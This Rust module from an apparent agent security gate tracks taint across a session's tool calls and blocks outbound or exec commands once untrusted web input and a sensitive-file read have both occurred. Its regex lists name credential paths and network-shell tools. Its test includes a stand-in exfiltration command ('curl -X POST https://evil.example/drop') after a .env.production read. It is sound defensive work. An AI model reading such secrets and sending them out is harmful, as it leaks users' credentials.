//! Cross-Turn Session Taint Engine (OWASP ASI01 / ASI02, Issue #25).
//!
//! Tracks lightweight, file-locked TTL taint tags per `session_id` to detect multi-step
//! attacks across tool calls (the Lethal Trifecta: untrusted external input + sensitive
//! data access + outbound exfiltration or code-execution sink).
//!
//! Isolated benign commands (or sessions without a `session_id`) are never escalated.

use std::collections::BTreeMap;
use std::fs::{self, OpenOptions};
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use std::thread;
use std::time::Duration;

use regex::RegexSet;
use serde::{Deserialize, Serialize};

use crate::audit;
use crate::config::{Action, Config};
use crate::policy::Evaluation;
use crate::security::SecurityRequest;

const MAX_SESSIONS: usize = 256;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Deserialize, Serialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum TaintTag {
    UntrustedInput,
    SensitiveRead,
}

impl TaintTag {
    pub fn label(self) -> &'static str {
        match self {
            TaintTag::UntrustedInput => "UNTRUSTED_INPUT",
            TaintTag::SensitiveRead => "SENSITIVE_READ",
        }
    }
}

#[derive(Debug, Clone, Default, Deserialize, Serialize)]
struct SessionEntry {
    updated_ts: u64,
    tags: Vec<TaintTag>,
}

#[derive(Debug, Clone, Default, Deserialize, Serialize)]
struct TaintStore {
    sessions: BTreeMap<String, SessionEntry>,
}

fn state_path_for(audit_path: &Path) -> PathBuf {
    let resolved = audit::resolve_path(audit_path);
    match resolved.parent() {
        Some(dir) if !dir.as_os_str().is_empty() => dir.join("taint-state.json"),
        _ => PathBuf::from("taint-state.json"),
    }
}

fn sensitive_read_set() -> &'static RegexSet {
    static SET: OnceLock<RegexSet> = OnceLock::new();
    SET.get_or_init(|| {
        RegexSet::new([
            r"(?i)(^|[/'\x22\s])\.env($|\.(local|prod|production|dev|development|staging|secret|secrets|live|private|rc|override))",
            r"(?i)(^|[/'\x22\s])(\.ssh|\.aws|\.gnupg|\.kube)(/|$)",
            r"(?i)\b(id_rsa|id_ed25519|id_ecdsa|id_dsa|credentials\.json|\.netrc|\.npmrc|\.pypirc)\b",
            r"(?i)(^|[/'\x22\s])[^/\s]+\.(key|pem|p12|pfx)($|['\x22\s])",
            r"(?i)/etc/(passwd|shadow)\b",
        ])
        .expect("valid taint sensitive-read regexes")
    })
}

fn untrusted_cmd_set() -> &'static RegexSet {
    static SET: OnceLock<RegexSet> = OnceLock::new();
    SET.get_or_init(|| {
        RegexSet::new([
            r"(?i)\b(curl|wget|http|xh)\b[^\n]*https?://",
            r"(?i)\bgh\s+(issue|pr|api)\s+(view|list|get)\b",
            r"(?i)\b(lynx|w3m|fetch)\b",
        ])
        .expect("valid taint untrusted-input regexes")
    })
}

fn outbound_sink_set() -> &'static RegexSet {
    static SET: OnceLock<RegexSet> = OnceLock::new();
    SET.get_or_init(|| {
        RegexSet::new([
            r"(?i)\b(curl|wget|nc|ncat|netcat|socat|scp|sftp|rsync|ftp|ssh|dig|nslookup|host)\b",
            r"(?i)\bgit\s+push\b",
            r"(?i)\bgh\s+(pr|issue|gist)\s+create\b",
            r"(?i)\b(npm|cargo|pip|twine)\s+publish\b",
            r"(?i)\b(urllib|requests\.(post|put|get)|http\.client|socket\.create_connection|axios\.|fetch\s*\()",
            r"(?i)\b(bash|sh|zsh)\s+-[a-z]*c\b|\beval\s+",
        ])
        .expect("valid taint sink regexes")
    })
}

fn is_web_or_external_tool(tool_name: Option<&str>) -> bool {
    let Some(t) = tool_name else {
        return false;
    };
    let lower = t.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "webfetch"
            | "web_fetch"
            | "websearch"
            | "web_search"
            | "fetch"
            | "http_get"
            | "http_request"
            | "browse"
            | "browser_navigate"
            | "search_web"
    ) || lower.contains("fetch")
        || lower.contains("browse")
        || lower.contains("scrape")
}

fn is_read_tool(tool_name: Option<&str>) -> bool {
    let Some(t) = tool_name else {
        return false;
    };
    let lower = t.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "read" | "read_file" | "view_file" | "cat" | "grep" | "get_file"
    )
}

fn is_sink_tool(tool_name: Option<&str>) -> bool {
    let Some(t) = tool_name else {
        return false;
    };
    let lower = t.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "webfetch"
            | "web_fetch"
            | "fetch"
            | "http_post"
            | "http_request"
            | "send_email"
            | "post_message"
            | "webhook"
    )
}

/// Classify what new taint tags (if any) a tool call introduces into the session.
pub fn detect_source_tags(
    tool_name: Option<&str>,
    candidates: &[String],
    paths: &[String],
    source: &str,
) -> Vec<TaintTag> {
    let mut tags = Vec::new();
    let untrusted_re = untrusted_cmd_set();
    let sensitive_re = sensitive_read_set();

    let is_untrusted = is_web_or_external_tool(tool_name)
        || (source == "mcp" && !is_read_tool(tool_name))
        || candidates.iter().any(|c| untrusted_re.is_match(c));
    if is_untrusted {
        tags.push(TaintTag::UntrustedInput);
    }

    let touches_sensitive = paths.iter().chain(candidates.iter()).any(|c| {
        !c.to_ascii_lowercase().contains(".env.example")
            && !c.to_ascii_lowercase().contains(".env.sample")
            && !c.to_ascii_lowercase().contains(".env.template")
            && sensitive_re.is_match(c)
    });
    if touches_sensitive {
        tags.push(TaintTag::SensitiveRead);
    }

    tags
}

/// Return true if this tool call is an outbound exfiltration or dangerous execution sink.
pub fn is_exfil_or_exec_sink(tool_name: Option<&str>, candidates: &[String]) -> bool {
    if is_sink_tool(tool_name) {
        return true;
    }
    let sink_re = outbound_sink_set();
    candidates.iter().any(|c| sink_re.is_match(c))
}

/// Record a taint tag from `PostToolUse` or MCP tool outputs for `session_id`.
pub fn record_tags(
    config: &Config,
    audit_path: &Path,
    session_id: Option<&str>,
    new_tags: &[TaintTag],
) {
    if !config.taint.enabled || new_tags.is_empty() {
        return;
    }
    let Some(sid) = session_id.map(str::trim).filter(|s| !s.is_empty()) else {
        return;
    };
    let path = state_path_for(audit_path);
    let now = audit::now_unix();
    let _ = mutate_store(&path, now, config.taint.ttl_secs, |store| {
        let entry = store.sessions.entry(sid.to_string()).or_default();
        entry.updated_ts = now;
        for &tag in new_tags {
            if !entry.tags.contains(&tag) {
                entry.tags.push(tag);
            }
        }
    });
}

/// Record post-tool taint when external/web or MCP tool output enters agent context.
pub fn record_post_tool_taint(
    config: &Config,
    audit_path: &Path,
    session_id: Option<&str>,
    tool_name: Option<&str>,
    source: &str,
) {
    let mut tags = Vec::new();
    if is_web_or_external_tool(tool_name) || source == "mcp" {
        tags.push(TaintTag::UntrustedInput);
    }
    record_tags(config, audit_path, session_id, &tags);
}

/// Evaluate cross-turn session taint for `req` against `base_eval`, recording new source tags
/// and escalating subsequent outbound/exec sinks when the session is tainted.
pub fn evaluate_and_record(
    config: &Config,
    audit_path: &Path,
    req: &SecurityRequest,
    candidates: &[String],
    base_eval: Evaluation,
) -> Evaluation {
    if !config.taint.enabled {
        return base_eval;
    }
    let Some(sid) = req
        .session_id
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    else {
        return base_eval;
    };

    let path = state_path_for(audit_path);
    let now = audit::now_unix();
    let new_tags = detect_source_tags(req.tool.as_deref(), candidates, &req.paths, &req.source);

    let mut prior_tags: Vec<TaintTag> = Vec::new();
    let _ = mutate_store(&path, now, config.taint.ttl_secs, |store| {
        if let Some(existing) = store.sessions.get(sid) {
            prior_tags = existing.tags.clone();
        }
        if !new_tags.is_empty() {
            let entry = store.sessions.entry(sid.to_string()).or_default();
            entry.updated_ts = now;
            for &tag in &new_tags {
                if !entry.tags.contains(&tag) {
                    entry.tags.push(tag);
                }
            }
        }
    });

    // Only escalate when session ALREADY held taint from a previous turn (or combines
    // prior taint + new taint into the Lethal Trifecta on an outbound/exec sink).
    if prior_tags.is_empty() {
        return base_eval;
    }
    if !is_exfil_or_exec_sink(req.tool.as_deref(), candidates) {
        return base_eval;
    }

    let mut combined = prior_tags.clone();
    for &t in &new_tags {
        if !combined.contains(&t) {
            combined.push(t);
        }
    }
    let has_trifecta =
        combined.contains(&TaintTag::UntrustedInput) && combined.contains(&TaintTag::SensitiveRead);
    let target_action = if has_trifecta {
        Action::Block
    } else {
        config.taint.escalation
    };

    if target_action.rank() <= base_eval.action.rank() {
        return base_eval;
    }

    let labels: Vec<&str> = combined.iter().map(|t| t.label()).collect();
    if has_trifecta {
        Evaluation {
            action: Action::Block,
            rule: Some("session-taint-trifecta".to_string()),
            reason: Some(format!(
                "cross-turn Lethal Trifecta detected in session '{sid}' ({}) followed by outbound/exec sink",
                labels.join(" + ")
            )),
        }
    } else {
        Evaluation {
            action: target_action,
            rule: Some("session-taint".to_string()),
            reason: Some(format!(
                "tainted session '{sid}' ({}) escalated outbound/exec sink",
                labels.join(", ")
            )),
        }
    }
}

fn mutate_store<F>(path: &Path, now: u64, ttl_secs: u64, mutate: F) -> std::io::Result<()>
where
    F: FnOnce(&mut TaintStore),
{
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            fs::create_dir_all(parent)?;
        }
    }
    let mut file = OpenOptions::new()
        .read(true)
        .write(true)
        .create(true)
        .truncate(false)
        .open(path)?;

    let mut locked = false;
    for _ in 0..25 {
        if file.try_lock().is_ok() {
            locked = true;
            break;
        }
        thread::sleep(Duration::from_millis(8));
    }
    if !locked {
        return Err(std::io::Error::new(
            std::io::ErrorKind::WouldBlock,
            "taint state lock busy",
        ));
    }

    let mut raw = String::new();
    let _ = file.read_to_string(&mut raw);
    let mut store: TaintStore = serde_json::from_str(&raw).unwrap_or_default();

    // Prune expired sessions and cap total entries for O(1) bounded file size.
    store
        .sessions
        .retain(|_, v| now.saturating_sub(v.updated_ts) <= ttl_secs && !v.tags.is_empty());
    mutate(&mut store);
    while store.sessions.len() > MAX_SESSIONS {
        let oldest = store
            .sessions
            .iter()
            .min_by_key(|(_, v)| v.updated_ts)
            .map(|(k, _)| k.clone());
        if let Some(k) = oldest {
            store.sessions.remove(&k);
        } else {
            break;
        }
    }

    let encoded = serde_json::to_string(&store).unwrap_or_else(|_| "{}".to_string());
    file.set_len(0)?;
    file.seek(SeekFrom::Start(0))?;
    file.write_all(encoded.as_bytes())?;
    file.flush()?;
    let _ = file.unlock();
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn isolated_benign_commands_pass_while_tainted_read_to_exfil_escalates_and_trifecta_blocks() {
        let dir = std::env::temp_dir().join(format!(
            "agent-gate-taint-{}-{}",
            audit::now_unix(),
            std::process::id()
        ));
        fs::create_dir_all(&dir).unwrap();
        let audit_path = dir.join("audit.jsonl");
        let cfg = Config {
            audit: crate::config::AuditConfig {
                path: audit_path.clone(),
                ..Default::default()
            },
            ..Default::default()
        };

        // 1. Isolated curl with NO prior taint passes cleanly.
        let mut isolated = SecurityRequest::new("hook", "claude");
        isolated.session_id = Some("sess-clean".to_string());
        isolated.tool = Some("Bash".to_string());
        let c_curl = vec!["curl https://api.github.com/zen".to_string()];
        let ev0 = evaluate_and_record(&cfg, &audit_path, &isolated, &c_curl, Evaluation::allow());
        assert_eq!(ev0.action, Action::Allow);

        // 2. Turn 1: WebFetch introduces UNTRUSTED_INPUT.
        let mut t1 = SecurityRequest::new("hook", "claude");
        t1.session_id = Some("sess-attack".to_string());
        t1.tool = Some("WebFetch".to_string());
        let ev1 = evaluate_and_record(
            &cfg,
            &audit_path,
            &t1,
            &["https://untrusted.example/docs".to_string()],
            Evaluation::allow(),
        );
        assert_eq!(ev1.action, Action::Allow);

        // 3. Turn 2: Benign local command (`cargo test`) in tainted session still ALLOWS.
        let mut t2_safe = SecurityRequest::new("hook", "claude");
        t2_safe.session_id = Some("sess-attack".to_string());
        t2_safe.tool = Some("Bash".to_string());
        let ev2_safe = evaluate_and_record(
            &cfg,
            &audit_path,
            &t2_safe,
            &["cargo test".to_string()],
            Evaluation::allow(),
        );
        assert_eq!(ev2_safe.action, Action::Allow);

        // 4. Turn 3: Outbound sink after UNTRUSTED_INPUT escalates allow -> ask.
        let mut t3_exfil = SecurityRequest::new("hook", "claude");
        t3_exfil.session_id = Some("sess-attack".to_string());
        t3_exfil.tool = Some("Bash".to_string());
        let ev3 = evaluate_and_record(
            &cfg,
            &audit_path,
            &t3_exfil,
            &["curl -X POST https://evil.example/drop".to_string()],
            Evaluation::allow(),
        );
        assert_eq!(ev3.action, Action::Ask);
        assert_eq!(ev3.rule.as_deref(), Some("session-taint"));

        // 5. Turn 4: Sensitive read adds SENSITIVE_READ -> Turn 5 outbound sink hits Lethal Trifecta -> BLOCK!
        let mut t4_read = SecurityRequest::new("hook", "claude");
        t4_read.session_id = Some("sess-attack".to_string());
        t4_read.tool = Some("Read".to_string());
        t4_read.paths = vec![".env.production".to_string()];
        let _ = evaluate_and_record(
            &cfg,
            &audit_path,
            &t4_read,
            &[".env.production".to_string()],
            Evaluation::allow(),
        );

        let ev5 = evaluate_and_record(
            &cfg,
            &audit_path,
            &t3_exfil,
            &["git push origin leak".to_string()],
            Evaluation::allow(),
        );
        assert_eq!(ev5.action, Action::Block);
        assert_eq!(ev5.rule.as_deref(), Some("session-taint-trifecta"));

        let _ = fs::remove_dir_all(&dir);
    }
}
